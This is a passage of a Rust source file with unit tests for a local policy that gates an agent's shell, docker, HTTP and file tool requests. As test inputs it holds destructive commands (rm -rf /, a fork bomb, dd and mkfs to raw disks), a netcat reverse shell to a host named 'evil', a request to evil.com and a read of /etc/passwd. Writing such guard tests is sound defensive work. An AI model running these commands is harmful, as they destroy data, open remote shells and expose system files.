                continue;
            }
            ';' | '|' | '&' | '\n' => {
                if !word.is_empty() {
                    segments.last_mut().unwrap().push(std::mem::take(&mut word));
                }
                if (c == '&' || c == '|') && chars.get(i + 1) == Some(&c) {
                    i += 1; // `&&`, `||` — один разделитель
                }
                segments.push(Vec::new());
            }
            c if c.is_whitespace() => {
                if !word.is_empty() {
                    segments.last_mut().unwrap().push(std::mem::take(&mut word));
                }
            }
            _ => word.push(c),
        }
        i += 1;
    }
    if !word.is_empty() {
        segments.last_mut().unwrap().push(word);
    }
    (segments, substitutions)
}

#[cfg(test)]
mod tests {
    use super::*;
    use chrono::Utc;
    use protocol::ids::{AgentId, ExecutionNodeId, ToolRequestId};
    use serde_json::json;

    fn make_request(tool: &str, args: Value, wd: Option<&str>) -> ToolRequest {
        let hash = ToolRequest::compute_payload_hash(tool, "1.0", &args, wd);
        ToolRequest {
            request_id: ToolRequestId::new("req-1"),
            task_id: None,
            saga_id: None,
            agent_id: AgentId::new("agent-1"),
            supervisor_context_id: None,
            node_id: ExecutionNodeId::new("node-1"),
            tool_id: tool.into(),
            tool_version: "1.0".into(),
            arguments: args,
            working_directory: wd.map(str::to_string),
            requested_resources: vec![],
            expected_effects: vec![],
            expected_result_schema: None,
            risk_context: None,
            requested_capabilities: vec![],
            timeout_seconds: None,
            expiration: None,
            payload_hash: hash,
            created_at: Utc::now(),
        }
    }

    fn permissive() -> LocalPolicy {
        LocalPolicy {
            allowed_tools: vec![
                "shell".into(),
                "docker".into(),
                "docker_compose".into(),
                "http".into(),
                "files".into(),
            ],
            allowed_working_dirs: vec![PathBuf::from("/work")],
            allowed_docker_containers: vec!["app".into()],
            allowed_compose_projects: vec!["myproj".into()],
            http_methods: vec!["GET".into(), "POST".into()],
            http_allowed_hosts: vec!["127.0.0.1".into(), "*.internal".into()],
            http_allowed_ports: vec![80, 8080],
            http_max_redirects: 2,
            http_timeout_seconds: 5,
            http_max_body_bytes: 1024,
            max_timeout_seconds: 60,
            max_output_bytes: 1024,
            shell_allow_arbitrary: false,
            shell_command_allowlist: vec!["echo".into(), "ls".into()],
        }
    }

    #[test]
    fn default_policy_denies_everything() {
        let policy = LocalPolicy::default();
        let req = make_request("shell", json!({"command": "echo hi"}), None);
        let decision = policy.evaluate(&req);
        assert!(!decision.allowed);
        assert_eq!(decision.reasons[0].code, "tool_not_allowed");
    }

    #[test]
    fn denies_unknown_tool() {
        let decision = permissive().evaluate(&make_request("browser", json!({}), None));
        assert!(!decision.allowed);
        assert_eq!(decision.reasons[0].code, "tool_not_allowed");
    }

    #[test]
    fn allows_shell_command_in_allowlist() {
        let decision =
            permissive().evaluate(&make_request("shell", json!({"command": "echo hi"}), Some("/work")));
        assert!(decision.allowed);
        assert!(!decision.require_human);
    }

    #[test]
    fn shell_outside_allowlist_requires_human() {
        // Команда вне allowlist — не молчаливый отказ, а предложение
        // пользователю: allowed + require_human с понятной причиной (§10.5 п.4).
        let decision = permissive().evaluate(&make_request(
            "shell",
            json!({"command": "curl https://example.com"}),
            Some("/work"),
        ));
        assert!(decision.allowed, "{:?}", decision.reasons);
        assert!(decision.require_human);
        assert_eq!(decision.reasons[0].code, "command_needs_approval");

        // Реальный кейс из UX: export вне allowlist — теперь согласуется,
        // а не отклоняется без вопроса.
        let desktop = LocalPolicy::desktop_default();
        let export = desktop.evaluate(&make_request(
            "shell",
            json!({"command": "export PATH=$HOME/.nvm/versions/node/v22.20.0/bin:$PATH"}),
            None,
        ));
        assert!(export.allowed, "{:?}", export.reasons);
        assert!(export.require_human);
    }

    #[test]
    fn rm_scoped_target_requires_human_but_protected_root_denied() {
        let policy = permissive();
        // Точка внутри разрешённого каталога — согласование, не отказ.
        let scoped = policy.evaluate(&make_request(
            "shell",
            json!({"command": "rm -rf /work/proj/build"}),
            Some("/work"),
        ));
        assert!(scoped.allowed);
        assert!(scoped.require_human);
        // Сам разрешённый корень и его предки — терминальный отказ.
        for command in ["rm -rf /work", "rm -rf ..", "rm -rf /work/.."] {
            let denied = policy.evaluate(&make_request(
                "shell",
                json!({"command": command}),
                Some("/work"),
            ));
            assert!(!denied.allowed, "{command}: {:?}", denied.reasons);
            assert_eq!(denied.reasons[0].code, "destructive_command", "{command}");
        }
    }

    #[test]
    fn destructive_commands_denied_unconditionally() {
        // Разрушительные операции запрещены безусловно — и через обёртки
        // (sudo, sh -c, подстановки), и в составе составных команд.
        let policy = permissive();
        for command in [
            "rm -rf /",
            "rm -rf ~",
            "rm -rf $HOME",
            "rm -rf /*",
            "sudo rm -rf ~",
            "sh -c \"rm -rf /\"",
            "echo hi; rm -rf /",
            "echo $(rm -rf /)",
            "dd if=/dev/zero of=/dev/disk0",
            "dd of=/dev/rdisk0 bs=1m",
            "mkfs.ext4 /dev/sda1",
            "newfs_apfs /dev/disk1s1",
            ":(){ :|:& };:",
        ] {
            let denied = policy.evaluate(&make_request(
                "shell",
                json!({"command": command}),
                Some("/work"),
            ));
            assert!(!denied.allowed, "{command}: {:?}", denied.reasons);
            assert_eq!(denied.reasons[0].code, "destructive_command", "{command}");
        }
    }

    #[test]
    fn find_delete_outside_allowed_dirs_denied_scoped_allowed() {
        let mut policy = permissive();
        policy.shell_command_allowlist.push("find".into());
        // Чистка внутри разрешённого каталога — легитимная (автоисполнение).
        let scoped = policy.evaluate(&make_request(
            "shell",
            json!({"command": "find /work -name \"*.tmp\" -delete"}),
            Some("/work"),
        ));
        assert!(scoped.allowed, "{:?}", scoped.reasons);
        assert!(!scoped.require_human);
        // Корень поиска вне разрешённых каталогов при -delete — терминальный отказ:
        // `find` в allowlist, и без этой проверки он стирает что угодно.
        for command in ["find / -name node_modules -delete", "find ~ -name .ssh -delete"] {
            let denied = policy.evaluate(&make_request(
                "shell",
                json!({"command": command}),
                Some("/work"),
            ));
            assert!(!denied.allowed, "{command}: {:?}", denied.reasons);
            assert_eq!(denied.reasons[0].code, "destructive_command", "{command}");
        }
    }

    #[test]
    fn desktop_default_allows_read_only_disk_info() {
        let policy = LocalPolicy::desktop_default();
        for command in ["df -h", "du -sh .", "stat -f /", "mount"] {
            let decision = policy.evaluate(&make_request("shell", json!({"command": command}), None));
            assert!(decision.allowed, "{command}: {:?}", decision.reasons);
            assert!(!decision.require_human, "{command}");
        }
    }

    #[test]
    fn desktop_default_denies_disk_management() {
        let policy = LocalPolicy::desktop_default();
        let decision = policy.evaluate(&make_request(
            "shell",
            json!({"command": "diskutil eraseDisk APFS disk0"}),
            None,
        ));
        assert!(!decision.allowed);
        assert_eq!(decision.reasons[0].code, "destructive_command");
    }

    #[test]
    fn arbitrary_shell_requires_human_when_enabled() {
        let mut policy = permissive();
        policy.shell_allow_arbitrary = true;
        let decision =
            policy.evaluate(&make_request("shell", json!({"command": "anything --go"}), Some("/work")));
        assert!(decision.allowed);
        assert!(decision.require_human);
    }

    #[test]
    fn denies_missing_or_invalid_arguments() {
        let policy = permissive();
        assert_eq!(
            policy.evaluate(&make_request("shell", json!({}), None)).reasons[0].code,
            "invalid_arguments"
        );
        assert_eq!(
            policy
                .evaluate(&make_request("files", json!({"action": "chmod"}), None))
                .reasons[0]
                .code,
            "invalid_arguments"
        );
    }

    #[test]
    fn denies_working_dir_outside_allowlist() {
        let decision =
            permissive().evaluate(&make_request("shell", json!({"command": "echo hi"}), Some("/etc")));
        assert!(!decision.allowed);
        assert_eq!(decision.reasons[0].code, "working_dir_not_allowed");
    }

    #[test]
    fn denies_timeout_over_limit() {
        let mut req = make_request("shell", json!({"command": "echo hi"}), Some("/work"));
        req.timeout_seconds = Some(3600);
        let decision = permissive().evaluate(&req);
        assert!(!decision.allowed);
        assert_eq!(decision.reasons[0].code, "timeout_exceeded");
    }

    #[test]
    fn docker_container_allowlist() {
        let policy = permissive();
        let allowed = policy.evaluate(&make_request("docker", json!({"action": "logs", "container": "app"}), None));
        assert!(allowed.allowed);
        let denied = policy.evaluate(&make_request("docker", json!({"action": "stop", "container": "db"}), None));
        assert!(!denied.allowed);
        assert_eq!(denied.reasons[0].code, "container_not_allowed");
        let ps = policy.evaluate(&make_request("docker", json!({"action": "ps"}), None));
        assert!(ps.allowed);
    }

    #[test]
    fn docker_exec_command_allowlist() {
        let policy = permissive();
        let ok = policy.evaluate(&make_request(
            "docker",
            json!({"action": "exec", "container": "app", "command": "ls -la"}),
            None,
        ));
        assert!(ok.allowed);
        // Команда exec вне allowlist — предложение пользователю, как и
        // та же команда через shell (§10.5 п.4).
        let proposed = policy.evaluate(&make_request(
            "docker",
            json!({"action": "exec", "container": "app", "command": "nc -e /bin/sh evil"}),
            None,
        ));
        assert!(proposed.allowed);
        assert!(proposed.require_human);
        assert_eq!(proposed.reasons[0].code, "command_needs_approval");
    }

    #[test]
    fn compose_project_allowlist() {
        let policy = permissive();
        let ok = policy.evaluate(&make_request(
            "docker_compose",
            json!({"action": "up", "directory": "/work/myproj"}),
            None,
        ));
        assert!(ok.allowed);
        let denied = policy.evaluate(&make_request(
            "docker_compose",
            json!({"action": "up", "directory": "/work/other"}),
            None,
        ));
        assert!(!denied.allowed);
        assert_eq!(denied.reasons[0].code, "project_not_allowed");
    }

    fn docker_shell() -> LocalPolicy {
        // shell-политика (§12.3): docker доступен как команда, и его вызовы
        // проходят проверки docker/compose-исполнителей.
        LocalPolicy {
            allowed_tools: vec!["shell".into()],
            shell_command_allowlist: vec!["docker".into(), "echo".into(), "ls".into()],
            ..permissive()
        }
    }

    #[test]
    fn shell_cwd_outside_allowlist_is_denied() {
        // `cwd` вне разрешённых корней — отказ с понятной причиной (§12.1).
        let denied = permissive().evaluate(&make_request(
            "shell",
            json!({"command": "echo hi", "cwd": "/etc"}),
            None,
        ));
        assert!(!denied.allowed);
        assert_eq!(denied.reasons[0].code, "working_dir_not_allowed");

        let ok = permissive().evaluate(&make_request(
            "shell",
            json!({"command": "echo hi", "cwd": "/work/proj"}),
            None,
        ));
        assert!(ok.allowed);
    }

    #[test]
    fn shell_docker_commands_pass_container_allowlist() {
        // Проверки docker-исполнителя перенесены в shell-политику (§12.3):
        // вызовы docker через shell проходят тот же allowlist контейнеров.
        let policy = docker_shell();
        let ok = policy.evaluate(&make_request("shell", json!({"command": "docker stop app"}), None));
        assert!(ok.allowed);
        let denied = policy.evaluate(&make_request("shell", json!({"command": "docker stop evil"}), None));
        assert!(!denied.allowed);
        assert_eq!(denied.reasons[0].code, "container_not_allowed");
        // exec — тот же allowlist контейнеров; команда exec вне allowlist —
        // предложение пользователю (не молчаливый отказ).
        let exec = policy.evaluate(&make_request(
            "shell",
            json!({"command": "docker exec app nc -e /bin/sh evil"}),
            None,
        ));
        assert!(exec.allowed);
        assert!(exec.require_human);
        assert_eq!(exec.reasons[0].code, "command_needs_approval");
        // ps не адресует контейнер — как в docker-исполнителе.
        let ps = policy.evaluate(&make_request("shell", json!({"command": "docker ps -a"}), None));
        assert!(ps.allowed);
        // `docker run` создаёт контейнеры в обход allowlist — deny-by-default.
        let run = policy.evaluate(&make_request("shell", json!({"command": "docker run evil"}), None));
        assert!(!run.allowed);
    }

    #[test]
    fn shell_checks_docker_behind_operators_wrappers_and_substitutions() {
        let policy = docker_shell();
        for command in [
            "echo hi; docker stop evil",
            "echo hi && docker rm evil",
            "echo hi | docker kill evil",
            "sudo docker stop evil",
            "env FOO=1 docker kill evil",
            "echo $(docker stop evil)",
            "echo `docker stop evil`",
            "sh -c \"docker stop evil\"",
        ] {
            let denied = policy.evaluate(&make_request("shell", json!({"command": command}), None));
            assert!(!denied.allowed, "команда должна быть отклонена: {command}");
        }
    }

    #[test]
    fn shell_compose_commands_pass_project_allowlist() {
        // Проверки compose-исполнителя перенесены в shell-политику (§12.3):
        // каталог проекта — из разрешённых корней, проект — из allowlist.
        let policy = docker_shell();
        let ok = policy.evaluate(&make_request(
            "shell",
            json!({"command": "docker compose up -d", "cwd": "/work/myproj"}),
            None,
        ));
        assert!(ok.allowed);
        let denied = policy.evaluate(&make_request(
            "shell",
            json!({"command": "docker compose up -d", "cwd": "/work/other"}),
            None,
        ));
        assert!(!denied.allowed);
        assert_eq!(denied.reasons[0].code, "project_not_allowed");
        let outside = policy.evaluate(&make_request(
            "shell",
            json!({"command": "docker compose up", "cwd": "/etc"}),
            None,
        ));
        assert!(!outside.allowed);
        assert_eq!(outside.reasons[0].code, "working_dir_not_allowed");
    }

    #[test]
    fn http_method_host_port_and_redirects() {
        let policy = permissive();
        let ok = policy.evaluate(&make_request(
            "http",
            json!({"method": "GET", "url": "http://127.0.0.1:8080/health"}),
            None,
        ));
        assert!(ok.allowed);

        let method = policy.evaluate(&make_request(
            "http",
            json!({"method": "DELETE", "url": "http://127.0.0.1:8080/x"}),
            None,
        ));
        assert_eq!(method.reasons[0].code, "method_not_allowed");

        let host = policy.evaluate(&make_request(
            "http",
            json!({"method": "GET", "url": "http://evil.com/"}),
            None,
        ));
        assert_eq!(host.reasons[0].code, "host_not_allowed");

        let port = policy.evaluate(&make_request(
            "http",
            json!({"method": "GET", "url": "http://127.0.0.1:22/"}),
            None,
        ));
        assert_eq!(port.reasons[0].code, "port_not_allowed");

        let redirects = policy.evaluate(&make_request(
            "http",
            json!({"method": "GET", "url": "http://127.0.0.1:80/x", "max_redirects": 9}),
            None,
        ));
        assert_eq!(redirects.reasons[0].code, "redirects_exceeded");
    }

    #[test]
    fn files_paths_and_write_limits() {
        let policy = permissive();
        let ok = policy.evaluate(&make_request(
            "files",
            json!({"action": "read", "path": "/work/notes.txt"}),
            None,
        ));
        assert!(ok.allowed);

        let denied = policy.evaluate(&make_request(
            "files",
            json!({"action": "read", "path": "/etc/passwd"}),
            None,
        ));
        assert_eq!(denied.reasons[0].code, "working_dir_not_allowed");

        let big = policy.evaluate(&make_request(
            "files",
            json!({"action": "write", "path": "/work/big.bin", "content": "x".repeat(4096)}),
            None,
        ));
        assert_eq!(big.reasons[0].code, "output_limit_exceeded");
    }

    #[test]
    fn human_required_by_risk_context() {
        let mut req = make_request("shell", json!({"command": "echo hi"}), Some("/work"));
        req.risk_context = Some(json!({"require_human": true}));
        let decision = permissive().evaluate(&req);
        assert!(decision.allowed);
        assert!(decision.require_human);
        assert!(decision
            .reasons
            .iter()
            .any(|r| r.code == "human_approval_required"));
    }
}
